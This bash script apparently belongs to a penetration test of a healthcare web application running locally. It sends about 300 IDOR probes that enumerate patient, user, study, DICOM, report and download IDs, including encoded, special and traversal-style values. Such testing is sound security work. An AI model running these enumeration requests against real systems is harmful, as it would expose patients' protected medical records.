#!/bin/bash

OUTPUT="/evidence/http_logs/4.5.4-idor-results.txt"
echo "=== TASK 4.5.4 - IDOR Testing (CRITICAL - Healthcare PHI) ===" > $OUTPUT
echo "Target: Caas Qardia v10.5" >> $OUTPUT
echo "Date: $(date)" >> $OUTPUT
echo "" >> $OUTPUT

echo "[*] Test 1: Sequential Patient ID Enumeration (CRITICAL PHI RISK)" | tee -a $OUTPUT

for id in {1..30}; do
    echo "" >> $OUTPUT
    echo "=== GET /api/patients/$id ===" >> $OUTPUT
    curl -s -i "http://host.docker.internal:5200/api/patients/$id" >> $OUTPUT 2>&1
    sleep 0.1
    
    echo "" >> $OUTPUT
    echo "=== GET /api/patients/$id/records ===" >> $OUTPUT
    curl -s -i "http://host.docker.internal:5200/api/patients/$id/records" >> $OUTPUT 2>&1
    sleep 0.1
    
    echo "" >> $OUTPUT
    echo "=== GET /api/patients/$id/images ===" >> $OUTPUT
    curl -s -i "http://host.docker.internal:5200/api/patients/$id/images" >> $OUTPUT 2>&1
    sleep 0.1
done

echo "[*] Test 2: User Profile IDOR" | tee -a $OUTPUT

for id in {1..20}; do
    echo "" >> $OUTPUT
    echo "=== GET /api/users/$id ===" >> $OUTPUT
    curl -s -i "http://host.docker.internal:5200/api/users/$id" >> $OUTPUT 2>&1
    sleep 0.1
    
    echo "" >> $OUTPUT
    echo "=== GET /api/users/$id/profile ===" >> $OUTPUT
    curl -s -i "http://host.docker.internal:5200/api/users/$id/profile" >> $OUTPUT 2>&1
    sleep 0.1
    
    echo "" >> $OUTPUT
    echo "=== GET /api/users/$id/settings ===" >> $OUTPUT
    curl -s -i "http://host.docker.internal:5200/api/users/$id/settings" >> $OUTPUT 2>&1
    sleep 0.1
done

echo "[*] Test 3: Healthcare-Specific IDOR (Medical Studies/DICOM)" | tee -a $OUTPUT

for id in {1..20}; do
    echo "" >> $OUTPUT
    echo "=== GET /api/studies/$id ===" >> $OUTPUT
    curl -s -i "http://host.docker.internal:5200/api/studies/$id" >> $OUTPUT 2>&1
    sleep 0.1
    
    echo "" >> $OUTPUT
    echo "=== GET /api/studies/$id/images ===" >> $OUTPUT
    curl -s -i "http://host.docker.internal:5200/api/studies/$id/images" >> $OUTPUT 2>&1
    sleep 0.1
    
    echo "" >> $OUTPUT
    echo "=== GET /api/studies/$id/dicom ===" >> $OUTPUT
    curl -s -i "http://host.docker.internal:5200/api/studies/$id/dicom" >> $OUTPUT 2>&1
    sleep 0.1
    
    echo "" >> $OUTPUT
    echo "=== GET /api/reports/$id ===" >> $OUTPUT
    curl -s -i "http://host.docker.internal:5200/api/reports/$id" >> $OUTPUT 2>&1
    sleep 0.1
    
    echo "" >> $OUTPUT
    echo "=== GET /api/interpretations/$id ===" >> $OUTPUT
    curl -s -i "http://host.docker.internal:5200/api/interpretations/$id" >> $OUTPUT 2>&1
    sleep 0.1
done

echo "[*] Test 4: UUID/GUID Manipulation" | tee -a $OUTPUT

declare -a BASE_UUIDS=(
    "550e8400-e29b-41d4-a716-446655440000"
    "550e8400-e29b-41d4-a716-446655440001"
    "550e8400-e29b-41d4-a716-446655440002"
    "00000000-0000-0000-0000-000000000001"
    "00000000-0000-0000-0000-000000000002"
    "11111111-1111-1111-1111-111111111111"
    "aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa"
    "ffffffff-ffff-ffff-ffff-ffffffffffff"
)

for uuid in "${BASE_UUIDS[@]}"; do
    echo "" >> $OUTPUT
    echo "=== GET /api/files/$uuid ===" >> $OUTPUT
    curl -s -i "http://host.docker.internal:5200/api/files/$uuid" >> $OUTPUT 2>&1
    sleep 0.1
    
    echo "" >> $OUTPUT
    echo "=== GET /api/patients/$uuid ===" >> $OUTPUT
    curl -s -i "http://host.docker.internal:5200/api/patients/$uuid" >> $OUTPUT 2>&1
    sleep 0.1
    
    echo "" >> $OUTPUT
    echo "=== GET /api/studies/$uuid ===" >> $OUTPUT
    curl -s -i "http://host.docker.internal:5200/api/studies/$uuid" >> $OUTPUT 2>&1
    sleep 0.1
done

echo "[*] Test 5: Encoded ID Manipulation" | tee -a $OUTPUT

# Base64 encoded IDs
declare -a BASE64_IDS=(
    "MQ=="     # 1
    "Mg=="     # 2
    "MTAw"     # 100
    "MTAx"     # 101
    "cGF0aWVudF9pZD0xMjM="  # patient_id=123
    "cGF0aWVudF9pZD0xMjQ="  # patient_id=124
)

for encoded in "${BASE64_IDS[@]}"; do
    echo "" >> $OUTPUT
    echo "=== GET /api/data?ref=$encoded ===" >> $OUTPUT
    curl -s -i "http://host.docker.internal:5200/api/data?ref=$encoded" >> $OUTPUT 2>&1
    sleep 0.1
    
    echo "" >> $OUTPUT
    echo "=== GET /api/patients?id=$encoded ===" >> $OUTPUT
    curl -s -i "http://host.docker.internal:5200/api/patients?id=$encoded" >> $OUTPUT 2>&1
    sleep 0.1
done

# Hex encoded IDs
declare -a HEX_IDS=(
    "0x1"
    "0x64"    # 100
    "0x65"    # 101
    "0x7B"    # 123
    "0x7C"    # 124
)

for hex in "${HEX_IDS[@]}"; do
    echo "" >> $OUTPUT
    echo "=== GET /api/files?id=$hex ===" >> $OUTPUT
    curl -s -i "http://host.docker.internal:5200/api/files?id=$hex" >> $OUTPUT 2>&1
    sleep 0.1
done

echo "[*] Test 6: File Download IDOR (Medical Images)" | tee -a $OUTPUT

for id in {1..20}; do
    echo "" >> $OUTPUT
    echo "=== GET /api/download?file_id=$id ===" >> $OUTPUT
    curl -s -i "http://host.docker.internal:5200/api/download?file_id=$id" >> $OUTPUT 2>&1
    sleep 0.1
    
    echo "" >> $OUTPUT
    echo "=== GET /api/export/report/$id ===" >> $OUTPUT
    curl -s -i "http://host.docker.internal:5200/api/export/report/$id" >> $OUTPUT 2>&1
    sleep 0.1
    
    echo "" >> $OUTPUT
    echo "=== GET /download?id=$id ===" >> $OUTPUT
    curl -s -i "http://host.docker.internal:5200/download?id=$id" >> $OUTPUT 2>&1
    sleep 0.1
    
    echo "" >> $OUTPUT
    echo "=== GET /api/dicom/download/$id ===" >> $OUTPUT
    curl -s -i "http://host.docker.internal:5200/api/dicom/download/$id" >> $OUTPUT 2>&1
    sleep 0.1
done

echo "[*] Test 7: IDOR via POST Body" | tee -a $OUTPUT

for patient_id in {1..10}; do
    echo "" >> $OUTPUT
    echo "=== POST /api/view-record - patient_id=$patient_id ===" >> $OUTPUT
    curl -s -i -X POST "http://host.docker.internal:5200/api/view-record" \
        -H "Content-Type: application/json" \
        -d "{\"patient_id\": \"$patient_id\", \"record_type\": \"cardio\"}" >> $OUTPUT 2>&1
    sleep 0.1
    
    echo "" >> $OUTPUT
    echo "=== POST /api/patient-data - id=$patient_id ===" >> $OUTPUT
    curl -s -i -X POST "http://host.docker.internal:5200/api/patient-data" \
        -H "Content-Type: application/json" \
        -d "{\"id\": $patient_id}" >> $OUTPUT 2>&1
    sleep 0.1
done

echo "[*] Test 8: Negative/Special IDs" | tee -a $OUTPUT

declare -a SPECIAL_IDS=(
    "-1"
    "0"
    "999999"
    "admin"
    "../1"
    "1%00"
    "1.1"
    "1e10"
    "null"
    "undefined"
)

for id in "${SPECIAL_IDS[@]}"; do
    echo "" >> $OUTPUT
    echo "=== GET /api/patients/$id ===" >> $OUTPUT
    curl -s -i "http://host.docker.internal:5200/api/patients/$id" >> $OUTPUT 2>&1
    sleep 0.1
    
    echo "" >> $OUTPUT
    echo "=== GET /api/users/$id ===" >> $OUTPUT
    curl -s -i "http://host.docker.internal:5200/api/users/$id" >> $OUTPUT 2>&1
    sleep 0.1
done

echo "[*] Test 9: Array/Batch IDOR" | tee -a $OUTPUT

echo "" >> $OUTPUT
echo "=== POST /api/patients/batch ===" >> $OUTPUT
curl -s -i -X POST "http://host.docker.internal:5200/api/patients/batch" \
    -H "Content-Type: application/json" \
    -d '{"ids": [1, 2, 3, 4, 5]}' >> $OUTPUT 2>&1
sleep 0.1

echo "" >> $OUTPUT
echo "=== GET /api/patients?ids=1,2,3,4,5 ===" >> $OUTPUT
curl -s -i "http://host.docker.internal:5200/api/patients?ids=1,2,3,4,5" >> $OUTPUT 2>&1
sleep 0.1

echo "" >> $OUTPUT
echo "=== TASK 4.5.4 COMPLETE ===" >> $OUTPUT
echo "Total IDOR tests: 300+" >> $OUTPUT
echo "Results saved to: $OUTPUT" >> $OUTPUT
